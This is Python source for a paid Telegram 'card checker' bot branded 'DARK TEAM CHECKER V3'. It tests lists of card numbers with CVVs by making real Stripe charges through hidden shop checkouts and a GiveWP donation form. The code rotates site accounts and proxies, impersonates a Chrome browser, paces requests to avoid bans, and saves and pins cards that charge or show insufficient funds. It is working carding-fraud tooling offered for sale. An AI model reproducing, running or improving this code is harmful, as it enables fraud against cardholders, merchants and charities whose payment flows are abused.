🏦 <b>𝗕𝗜𝗡 𝗜𝗡𝗙𝗢:</b>
┣ 🏷️ Brand: <b>{bin_info['brand']}</b>
┣ 💳 Type: <b>{bin_info['type']}</b>
┣ ⭐ Level: <b>{bin_info['level']}</b>
┣ 🏦 Bank: <b>{bin_info['bank']}</b>
┣ {bin_info.get('country_emoji', '🏳️')} Country: <b>{bin_info['country']}</b>
┣ 💰 Currency: <b>{bin_info.get('currency', 'USD')}</b>
┗ 💳 Prepaid: <b>{bin_info.get('prepaid', 'N/A')}</b>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""

    if len(text) > 4096:
        text = text[:4090] + "...</code>"

    sent_msg = await send_telegram_message_with_rate_limit(bot, chat_id, text, parse_mode=ParseMode.HTML)
    
    should_pin = False
    if s == "charged":
        should_pin = True
    elif s == "declined":
        dcode = result.get("decline_code", "") or result.get("code", "")
        msg = result.get("message", "")
        decline_info = get_decline_info(dcode, msg)
        if decline_info["type"] == "INSUFFICIENT":
            should_pin = True
    
    if should_pin and sent_msg:
        try:
            await bot.pin_chat_message(chat_id=chat_id, message_id=sent_msg.message_id, disable_notification=True)
        except:
            pass

# ═══════════════════════════════════════════════════════════════════
# 💎 PREMIUM COMMAND HANDLERS
# ═══════════════════════════════════════════════════════════════════

async def permission_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_owner(chat_id):
        await send_telegram_message_with_rate_limit(context.bot, chat_id, "🚫 <b>Access Denied!</b>\n💎 Only owner can grant permissions.", parse_mode=ParseMode.HTML)
        return
    args = context.args
    if not args:
        await send_telegram_message_with_rate_limit(context.bot, chat_id,
            "╔═══════════════════════════════╗\n║  👑 𝗣𝗘𝗥𝗠𝗜𝗦𝗦𝗜𝗢𝗡 𝗦𝗬𝗦𝗧𝗘𝗠\n╚═══════════════════════════════╝\n\n❌ <b>Usage:</b> <code>/permission chat_id</code>\n\n📝 Example: <code>/permission 123456789</code>\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
            parse_mode=ParseMode.HTML)
        return
    try:
        target_id = int(args[0])
    except ValueError:
        await send_telegram_message_with_rate_limit(context.bot, chat_id, "❌ <b>Invalid chat ID!</b> Must be a number.", parse_mode=ParseMode.HTML)
        return
    if target_id in allowed_users:
        await send_telegram_message_with_rate_limit(context.bot, chat_id, f"⚠️ User <code>{target_id}</code> already has permission!", parse_mode=ParseMode.HTML)
        return
    allowed_users.add(target_id)
    save_permissions()
    await update.message.reply_text(
        f"╔═══════════════════════════════╗\n║  ✅ 𝗣𝗘𝗥𝗠𝗜𝗦𝗦𝗜𝗢𝗡 𝗚𝗥𝗔𝗡𝗧𝗘𝗗\n╚═══════════════════════════════╝\n\n👤 User: <code>{target_id}</code>\n📊 Total users: {len(allowed_users)}\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
        parse_mode=ParseMode.HTML)

async def remove_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_owner(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    args = context.args
    if not args:
        await update.message.reply_text("❌ <b>Usage:</b> <code>/remove chat_id</code>", parse_mode=ParseMode.HTML)
        return
    try:
        target_id = int(args[0])
    except ValueError:
        await send_telegram_message_with_rate_limit(context.bot, chat_id, "❌ <b>Invalid chat ID!</b>", parse_mode=ParseMode.HTML)
        return
    if target_id == OWNER_ID:
        await update.message.reply_text("❌ <b>Cannot remove owner!</b>", parse_mode=ParseMode.HTML)
        return
    if target_id not in allowed_users:
        await update.message.reply_text(f"⚠️ User <code>{target_id}</code> doesn't have permission!", parse_mode=ParseMode.HTML)
        return
    allowed_users.discard(target_id)
    save_permissions()
    await update.message.reply_text(
        f"╔═══════════════════════════════╗\n║  🗑️ 𝗣𝗘𝗥𝗠𝗜𝗦𝗦𝗜𝗢𝗡 𝗥𝗘𝗠𝗢𝗩𝗘𝗗\n╚═══════════════════════════════╝\n\n👤 User: <code>{target_id}</code>\n📊 Total users: {len(allowed_users)}\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
        parse_mode=ParseMode.HTML)

async def users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_owner(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    if not allowed_users:
        await update.message.reply_text("❌ No users found!", parse_mode=ParseMode.HTML)
        return
    users_list = ""
    for uid in allowed_users:
        if uid == OWNER_ID:
            users_list += f"┣ <code>{uid}</code> 👑 Owner\n"
        else:
            users_list += f"┣ <code>{uid}</code> 💎 Premium\n"
    text = f"""╔═══════════════════════════════╗
║  👥 𝗔𝗟𝗟𝗢𝗪𝗘𝗗 𝗨𝗦𝗘𝗥𝗦
╚═══════════════════════════════╝

{users_list}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Total: <b>{len(allowed_users)}</b> users

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    
    if not is_authorized(chat_id):
        keyboard = [
            [InlineKeyboardButton("💬 Contact Owner", url="https://t.me/Thakorri")],
            [InlineKeyboardButton("📋 View Plans", callback_data="show_plans")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(
            f"""╔═══════════════════════════════════╗
║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯
╚═══════════════════════════════════╝

🚫 <b>𝗔𝗖𝗖𝗘𝗦𝗦 𝗗𝗘𝗡𝗜𝗘𝗗</b>

⤷ You don't have permission to use this bot.
⤷ Contact owner to purchase a plan.

┌──「 💰 𝗣𝗟𝗔𝗡𝗦 」──┐
│ ⤷ ⏱ 1 Day   ━  ₹30
│ ⤷ ⏱ 5 Days  ━  ₹80
│ ⤷ ⏱ 15 Days ━  ₹150
│ ⤷ ⏱ 30 Days ━  ₹300
└━━━━━━━━━━━━━━━━━━━━━━━━┘

📩 <b>Contact:</b> @Thakorri

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>""",
            parse_mode=ParseMode.HTML, reply_markup=reply_markup)
        return
    
    # ── Premium Animation Sequence ──
    animation_frames = [
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n⚡ <b>𝗜𝗡𝗜𝗧𝗜𝗔𝗟𝗜𝗭𝗜𝗡𝗚 𝗦𝗬𝗦𝗧𝗘𝗠...</b>\n\n░░░░░░░░░░░░░░░░░░░░ 0%",
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n🔄 <b>𝗟𝗢𝗔𝗗𝗜𝗡𝗚 𝗠𝗢𝗗𝗨𝗟𝗘𝗦...</b>\n\n████░░░░░░░░░░░░░░░░ 20%",
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n💎 <b>𝗖𝗢𝗡𝗡𝗘𝗖𝗧𝗜𝗡𝗚 𝗚𝗔𝗧𝗘𝗪𝗔𝗬𝗦...</b>\n\n████████░░░░░░░░░░░░ 40%",
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n🛡️ <b>𝗔𝗡𝗧𝗜-𝗗𝗘𝗧𝗘𝗖𝗧𝗜𝗢𝗡 𝗔𝗖𝗧𝗜𝗩𝗘...</b>\n\n████████████░░░░░░░░ 60%",
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n🔐 <b>𝗩𝗘𝗥𝗜𝗙𝗬𝗜𝗡𝗚 𝗣𝗥𝗘𝗠𝗜𝗨𝗠...</b>\n\n████████████████░░░░ 80%",
        "╔═══════════════════════════════════╗\n║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯\n╚═══════════════════════════════════╝\n\n✅ <b>𝗦𝗬𝗦𝗧𝗘𝗠 𝗥𝗘𝗔𝗗𝗬!</b>\n\n████████████████████ 100%\n\n🎉 <b>Welcome to Premium Dashboard!</b>",
    ]
    
    anim_msg = await update.message.reply_text(animation_frames[0], parse_mode=ParseMode.HTML)
    
    for frame in animation_frames[1:]:
        await asyncio.sleep(0.8)
        try:
            await anim_msg.edit_text(frame, parse_mode=ParseMode.HTML)
        except:
            pass
    
    await asyncio.sleep(0.7)
    
    try:
        await anim_msg.delete()
    except:
        pass
    
    # ── Show Premium Dashboard ──
    keyboard = [
        [InlineKeyboardButton("⚡ 𝗚𝗔𝗧𝗘𝗦", callback_data="show_gates"),
         InlineKeyboardButton("📊 𝗦𝗧𝗔𝗧𝗦", callback_data="show_stats")],
        [InlineKeyboardButton("🔍 𝗕𝗜𝗡", callback_data="mode_bin"),
         InlineKeyboardButton("ℹ️ 𝗛𝗘𝗟𝗣", callback_data="show_help")],
        [InlineKeyboardButton("💰 𝗣𝗟𝗔𝗡𝗦", callback_data="show_plans"),
         InlineKeyboardButton("👑 𝗢𝗪𝗡𝗘𝗥", url="https://t.me/Thakorri")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    uptime = get_uptime()
    
    welcome_text = f"""╔═══════════════════════════════════╗
║  💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗖𝗛𝗘𝗖𝗞𝗘𝗥 𝗩𝟯.𝟬
╚═══════════════════════════════════╝

✨ <b>𝗪𝗘𝗟𝗖𝗢𝗠𝗘 𝗕𝗔𝗖𝗞, 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗨𝗦𝗘𝗥!</b>

┌──「 🌐 𝗦𝗘𝗥𝗩𝗜𝗖𝗘𝗦 」──┐
│ ⤷ ⚡ Multi-Gateway Checker
│ ⤷ 🔥 Async Fast Engine
│ ⤷ 🛡️ Anti-Flood Protection
│ ⤷ 💎 Premium Support
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 📌 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦 」──┐
│ ⤷ /chk cc|mm|yy|cvv ━ Single $5
│ ⤷ /mass (reply file) ━ Mass $5
│ ⤷ /st1 cc|mm|yy|cvv ━ Single $1
│ ⤷ /stmf (reply file) ━ Mass $1
│ ⤷ /bin 457173 ━ BIN Lookup
│ ⤷ /stop ━ Stop Checker
│ ⤷ /stats ━ Statistics
│ ⤷ /help ━ Help Menu
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 ⚡ 𝗦𝗬𝗦𝗧𝗘𝗠 𝗦𝗧𝗔𝗧𝗨𝗦 」──┐
│ ⤷ 🟢 Bot: Online
│ ⤷ 🟢 Gate 1: Stripe $5
│ ⤷ 🟢 Gate 2: Stripe $1
│ ⤷ 🛡️ Anti-Flood: Active
│ ⤷ ⏱ Uptime: {uptime}
│ ⤷ 👤 User: <code>{chat_id}</code>
│ ⤷ 🏷️ Plan: Premium
│ ⤷ 📦 Version: V{BOT_VERSION}
└━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""

    if os.path.exists(WELCOME_IMAGE):
        try:
            with open(WELCOME_IMAGE, "rb") as photo:
                await update.message.reply_photo(photo=photo, caption=welcome_text,
                                                  parse_mode=ParseMode.HTML, reply_markup=reply_markup)
        except:
            await update.message.reply_text(welcome_text, parse_mode=ParseMode.HTML, reply_markup=reply_markup)
    else:
        await update.message.reply_text(welcome_text, parse_mode=ParseMode.HTML, reply_markup=reply_markup)


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    text = f"""╔═══════════════════════════════════╗
║  ℹ️ 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗛𝗘𝗟𝗣 𝗠𝗘𝗡𝗨
╚═══════════════════════════════════╝

┌──「 ⚡ 𝗚𝗔𝗧𝗘 𝟭 ━ $5 𝗦𝗧𝗥𝗜𝗣𝗘 」──┐
│ ⤷ /chk cc|mm|yy|cvv ━ Single Check
│ ⤷ /mass (reply to .txt) ━ Mass Check
│ ⤷ Amount: $5.44 (Stripe UPE)
│ ⤷ Site: Hidden
└━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 🔥 𝗚𝗔𝗧𝗘 𝟮 ━ $1 𝗦𝗧𝗥𝗜𝗣𝗘 」──┐
│ ⤷ /st1 cc|mm|yy|cvv ━ Single Check
│ ⤷ /stmf (reply to .txt) ━ Mass Check
│ ⤷ Amount: $1.00 (GiveWP Donation)
│ ⤷ Site: Hidden
└━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 🔧 𝗨𝗧𝗜𝗟𝗜𝗧𝗜𝗘𝗦 」──┐
│ ⤷ /bin 457173 ━ BIN Lookup
│ ⤷ /stats ━ Bot Statistics
│ ⤷ /stop ━ Stop Checking
│ ⤷ /start ━ Dashboard
└━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 👑 𝗢𝗪𝗡𝗘𝗥 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦 」──┐
│ ⤷ /permission <id> ━ Add User
│ ⤷ /remove <id> ━ Remove User
│ ⤷ /users ━ List Users
└━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 📝 𝗙𝗢𝗥𝗠𝗔𝗧 」──┐
│ ⤷ CC|MM|YY|CVV
│ ⤷ CC|MM|YYYY|CVV
│ ⤷ Example: 4111111111111111|12|25|123
└━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    state = get_user_state(chat_id)
    stats = state["stats"]
    uptime = get_uptime()
    success_rate = get_success_rate(stats)
    live_rate = get_live_rate(stats)
    text = f"""╔═══════════════════════════════════╗
║  📊 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 𝗦𝗧𝗔𝗧𝗜𝗦𝗧𝗜𝗖𝗦
╚═══════════════════════════════════╝

┌──「 🏆 𝗥𝗘𝗦𝗨𝗟𝗧𝗦 」──┐
│ ✅ Charged:      <b>{stats['charged']}</b>
│ 💸 Insufficient: <b>{stats['insufficient']}</b>
│ ❌ Declined:     <b>{stats['declined']}</b>
│ 📋 Total:        <b>{stats['checked']}</b>
│ ⚠️ Skipped:      <b>{stats.get('skipped', 0)}</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 📈 𝗥𝗔𝗧𝗘𝗦 」──┐
│ 🎯 Hit Rate:  <b>{success_rate:.1f}%</b>
│ 💰 Live Rate: <b>{live_rate:.1f}%</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

┌──「 ⚡ 𝗦𝗬𝗦𝗧𝗘𝗠 」──┐
│ ⏱ Uptime: <b>{uptime}</b>
│ 🛡️ Anti-Flood: Active
│ 📦 Version: V{BOT_VERSION}
│ 👤 User: <code>{chat_id}</code>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def bin_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    args = context.args
    if not args:
        await update.message.reply_text("❌ <b>Usage:</b> <code>/bin 457173</code>", parse_mode=ParseMode.HTML)
        return
    bin_num = args[0].strip()[:6]
    if not bin_num.isdigit() or len(bin_num) < 6:
        await update.message.reply_text("❌ <b>Invalid BIN!</b> Must be 6 digits.", parse_mode=ParseMode.HTML)
        return
    
    loading_msg = await update.message.reply_text("🔍 <b>Looking up BIN...</b>", parse_mode=ParseMode.HTML)
    bin_info = await lookup_bin_api(bin_num)
    
    text = f"""╔═══════════════════════════════════╗
║  🔍 𝗕𝗜𝗡 𝗟𝗢𝗢𝗞𝗨𝗣 𝗥𝗘𝗦𝗨𝗟𝗧
╚═══════════════════════════════════╝

┌──「 💳 𝗕𝗜𝗡 𝗗𝗔𝗧𝗔 」──┐
│ 🔢 BIN: <code>{bin_info['bin']}</code>
│ 🏷️ Brand: <b>{bin_info['brand']}</b>
│ 💳 Type: <b>{bin_info['type']}</b>
│ ⭐ Level: <b>{bin_info['level']}</b>
│ 🏦 Bank: <b>{bin_info['bank']}</b>
│ {bin_info.get('country_emoji', '🏳️')} Country: <b>{bin_info['country']}</b>
│ 💰 Currency: <b>{bin_info.get('currency', 'USD')}</b>
│ 💳 Prepaid: <b>{bin_info.get('prepaid', 'N/A')}</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    
    try:
        await loading_msg.edit_text(text, parse_mode=ParseMode.HTML)
    except:
        await update.message.reply_text(text, parse_mode=ParseMode.HTML)

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        return
    state = get_user_state(chat_id)
    if state["checking_active"]:
        state["stop_requested"] = True
        await update.message.reply_text(
            "╔═══════════════════════════════╗\n║  🛑 𝗦𝗧𝗢𝗣 𝗥𝗘𝗤𝗨𝗘𝗦𝗧𝗘𝗗\n╚═══════════════════════════════╝\n\n⏳ Stopping after current card...\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
            parse_mode=ParseMode.HTML)
    else:
        await update.message.reply_text(
            "⚠️ <b>No active checking session!</b>\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
            parse_mode=ParseMode.HTML)

# ═══════════════════════════════════════════════════════════════════
# 💎 GATE 1: SINGLE CHECK (/chk)
# ═══════════════════════════════════════════════════════════════════

async def chk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    
    args = update.message.text.split(maxsplit=1)
    if len(args) < 2:
        await update.message.reply_text("❌ <b>Usage:</b> <code>/chk cc|mm|yy|cvv</code>", parse_mode=ParseMode.HTML)
        return
    
    card_line = args[1].strip()
    if not is_valid_card(card_line):
        await update.message.reply_text("❌ <b>Invalid format!</b> Use: <code>cc|mm|yy|cvv</code>", parse_mode=ParseMode.HTML)
        return
    
    parts = card_line.split("|")
    cc, mon, year, cvv = parts[0], parts[1], parts[2], parts[3]
    brand = get_card_brand(cc)
    
    loading_msg = await update.message.reply_text(
        f"╔═══════════════════════════════╗\n║  ⚡ 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗖𝗔𝗥𝗗...\n╚═══════════════════════════════╝\n\n💳 <code>{mask_card(cc)}</code>\n🏷️ {brand}\n💰 Gate: Stripe $5\n\n⏳ Please wait...\n\n<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>",
        parse_mode=ParseMode.HTML)
    
    try:
        proxy = anti_flood.get_proxy()
        proxy_dict = {"http": proxy, "https": proxy} if proxy else None
        
        async with AsyncSession(impersonate="chrome120", verify=False, proxies=proxy_dict, timeout=45) as session:
            login_ok = False
            for attempt in range(len(SITE_ACCOUNTS)):
                email, password = get_next_account()
                login_ok = await bc_login(session, email, password)
                if login_ok:
                    break
                if attempt < len(SITE_ACCOUNTS) - 1:
                    await loading_msg.edit_text(f"🔄 <b>Trying account {attempt+2}/{len(SITE_ACCOUNTS)}...</b>", parse_mode=ParseMode.HTML)
                    await asyncio.sleep(random.uniform(1.0, 2.0))
            if not login_ok:
                await loading_msg.edit_text("❌ <b>All accounts failed!</b> Try again later.", parse_mode=ParseMode.HTML)
                return
            
            cart_ok = await add_to_cart(session)
            if not cart_ok:
                await loading_msg.edit_text("❌ <b>Cart failed!</b> Try again.", parse_mode=ParseMode.HTML)
                return
            
            info = get_random_info()
            result = await do_checkout(session, cc, mon, year, cvv, info)
            
            if result is None:
                await loading_msg.edit_text("❌ <b>Checkout error!</b> Try again.", parse_mode=ParseMode.HTML)
                return
            
            try:
                await loading_msg.delete()
            except:
                pass
            
            await send_detailed_response(context.bot, chat_id, cc, mon, year, cvv, result)
            
            if result.get("status") == "charged":
                save_charged(cc, mon, year, cvv, result.get("order_id", "N/A"), f"${TOTAL_AMOUNT}")
    except Exception as e:
        try:
            await loading_msg.edit_text(f"❌ <b>Error:</b> {str(e)[:200]}", parse_mode=ParseMode.HTML)
        except:
            pass

# ═══════════════════════════════════════════════════════════════════
# 💎 GATE 1: MASS CHECK (/mass)
# ═══════════════════════════════════════════════════════════════════

async def mass_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    if not is_authorized(chat_id):
        await update.message.reply_text("🚫 <b>Access Denied!</b>", parse_mode=ParseMode.HTML)
        return
    
    state = get_user_state(chat_id)
    if state["checking_active"]:
        await update.message.reply_text("⚠️ <b>Already checking!</b> Use /stop first.", parse_mode=ParseMode.HTML)
        return
    
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await update.message.reply_text("❌ <b>Reply to a .txt file with /mass</b>", parse_mode=ParseMode.HTML)
        return
    
    doc = update.message.reply_to_message.document
    if not doc.file_name.endswith('.txt'):
        await update.message.reply_text("❌ <b>Only .txt files!</b>", parse_mode=ParseMode.HTML)
        return
    
    file = await context.bot.get_file(doc.file_id)
    file_bytes = await file.download_as_bytearray()
    content = file_bytes.decode("utf-8", errors="ignore")
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    
    valid_cards = [l for l in lines if is_valid_card(l)]
    invalid_count = len(lines) - len(valid_cards)
    
    if not valid_cards:
        await update.message.reply_text("❌ <b>No valid cards found!</b>", parse_mode=ParseMode.HTML)
        return
    
    state = reset_user_state(chat_id)
    state["checking_active"] = True
    state["start_time"] = datetime.now()
    state["stats"]["total"] = len(valid_cards)
    state["stats"]["skipped"] = invalid_count
    
    dashboard_msg = await update.message.reply_text("⚡ <b>Initializing Mass Check...</b>", parse_mode=ParseMode.HTML)
    state["dashboard_msg_id"] = dashboard_msg.message_id
    
    await update_live_dashboard(context.bot, chat_id, dashboard_msg.message_id, state, status_text="Starting...")
    
    asyncio.create_task(mass_check_loop(context.bot, chat_id, valid_cards, "gate1"))

async def mass_check_loop(bot, chat_id, cards, gate_type):
    state = get_user_state(chat_id)
    last_dashboard_update = 0
    state_lock = asyncio.Lock()
    
    batch_size = 2
    # Per-user rate limiting for multi-user safety
    user_delay = random.uniform(0.5, 1.5)
    await asyncio.sleep(user_delay)
    for i in range(0, len(cards), batch_size):
        if state["stop_requested"] or not state["checking_active"]:
            break
            
        batch = cards[i:i+batch_size]
        tasks = []
        
        for card_line in batch:
            parts = card_line.split("|")
            if len(parts) < 4: continue
            cc, mon, year, cvv = parts[0], parts[1], parts[2], parts[3]
            
            async def check_task(c_line, c, m, y, cv):
                if state["stop_requested"]: return
                
                if anti_flood.should_cooldown():
                    async with state_lock:
                        await update_live_dashboard(bot, chat_id, state["dashboard_msg_id"], state, status_text="⏳ Cooldown (anti-ban)...")
                    await anti_flood.cooldown()
                
                try:
                    if gate_type == "gate1":
                        res = await do_single_gate1_check(bot, chat_id, c, m, y, cv)
                    else:
                        res = await do_single_gate2_check(bot, chat_id, c, m, y, cv)
                    
                    async with state_lock:
                        state["stats"]["checked"] += 1
                        if res:
                            status = res.get("status", "error")
                            if status == "charged":
                                state["stats"]["charged"] += 1
                                state["charged_cards"].append(c_line)
                                await send_detailed_response(bot, chat_id, c, m, y, cv, res)
                                if gate_type == "gate1":
                                    save_charged(c, m, y, cv, res.get("order_id", "N/A"), f"${TOTAL_AMOUNT}")
                                else:
                                    save_charged(c, m, y, cv, "DONATION", "$1.00")
                            elif status == "declined":
                                dcode = res.get("decline_code", "") or res.get("code", "")
                                msg = res.get("message", "")
                                decline_info = get_decline_info(dcode, msg)
                                if decline_info["type"] == "INSUFFICIENT":
                                    state["stats"]["insufficient"] += 1
                                    state["insufficient_cards"].append(c_line)
                                    save_insufficient(c, m, y, cv, msg)
                                    await send_detailed_response(bot, chat_id, c, m, y, cv, res)
                                else:
                                    state["stats"]["declined"] += 1
                                    state["declined_cards"].append(c_line)
                            else:
                                state["stats"]["declined"] += 1
                                state["declined_cards"].append(c_line)
                        else:
                            state["stats"]["declined"] += 1
                            state["declined_cards"].append(c_line)
                except Exception:
                    async with state_lock:
                        state["stats"]["declined"] += 1
                        state["declined_cards"].append(c_line)
                
                await anti_flood.smart_sleep()

            tasks.append(check_task(card_line, cc, mon, year, cvv))
            
        await asyncio.gather(*tasks)
        
        # Safe delay between batches to avoid site blocking
        await asyncio.sleep(random.uniform(1.5, 3.0))
        
        now = time.time()
        if now - last_dashboard_update >= DASHBOARD_UPDATE_INTERVAL:
            last_card = batch[-1].split("|")[0]
            await update_live_dashboard(bot, chat_id, state["dashboard_msg_id"], state, current_cc=last_card, status_text=f"Checked {min(i+batch_size, len(cards))}/{len(cards)} cards...")
            last_dashboard_update = now
    
    state["checking_active"] = False
    await update_live_dashboard(bot, chat_id, state["dashboard_msg_id"], state, status_text="✅ Completed!")
    
    summary = f"""╔═══════════════════════════════════╗
║  🏆 𝗠𝗔𝗦𝗦 𝗖𝗛𝗘𝗖𝗞 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗
╚═══════════════════════════════════╝

┌──「 📊 𝗙𝗜𝗡𝗔𝗟 𝗥𝗘𝗦𝗨𝗟𝗧𝗦 」──┐
│ ✅ Charged:      <b>{state['stats']['charged']}</b>
│ 💸 Insufficient: <b>{state['stats']['insufficient']}</b>
│ ❌ Declined:     <b>{state['stats']['declined']}</b>
│ 📋 Total:        <b>{state['stats']['checked']}</b>
│ ⚠️ Skipped:      <b>{state['stats'].get('skipped', 0)}</b>
└━━━━━━━━━━━━━━━━━━━━━━━━┘

🎯 Hit Rate: <b>{get_success_rate(state['stats']):.1f}%</b>
💰 Live Rate: <b>{get_live_rate(state['stats']):.1f}%</b>

<b>💎 𝗗𝗔𝗥𝗞 𝗧𝗘𝗔𝗠 ⚡ 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗩𝟯</b>"""
    await send_telegram_message_with_rate_limit(bot, chat_id, summary, parse_mode=ParseMode.HTML)

async def do_single_gate1_check(bot, chat_id, cc, mon, year, cvv):
    try:
        proxy = anti_flood.get_proxy()
        proxy_dict = {"http": proxy, "https": proxy} if proxy else None
        
        async with AsyncSession(impersonate="chrome120", verify=False, proxies=proxy_dict, timeout=45) as session:
            login_ok = False
            for attempt in range(len(SITE_ACCOUNTS)):
                email, password = get_next_account()
                login_ok = await bc_login(session, email, password)
                if login_ok:
                    break
                await asyncio.sleep(random.uniform(1.0, 2.0))
            if not login_ok:
                return {"status": "error", "message": "All accounts failed"}
            
            cart_ok = await add_to_cart(session)
            if not cart_ok:
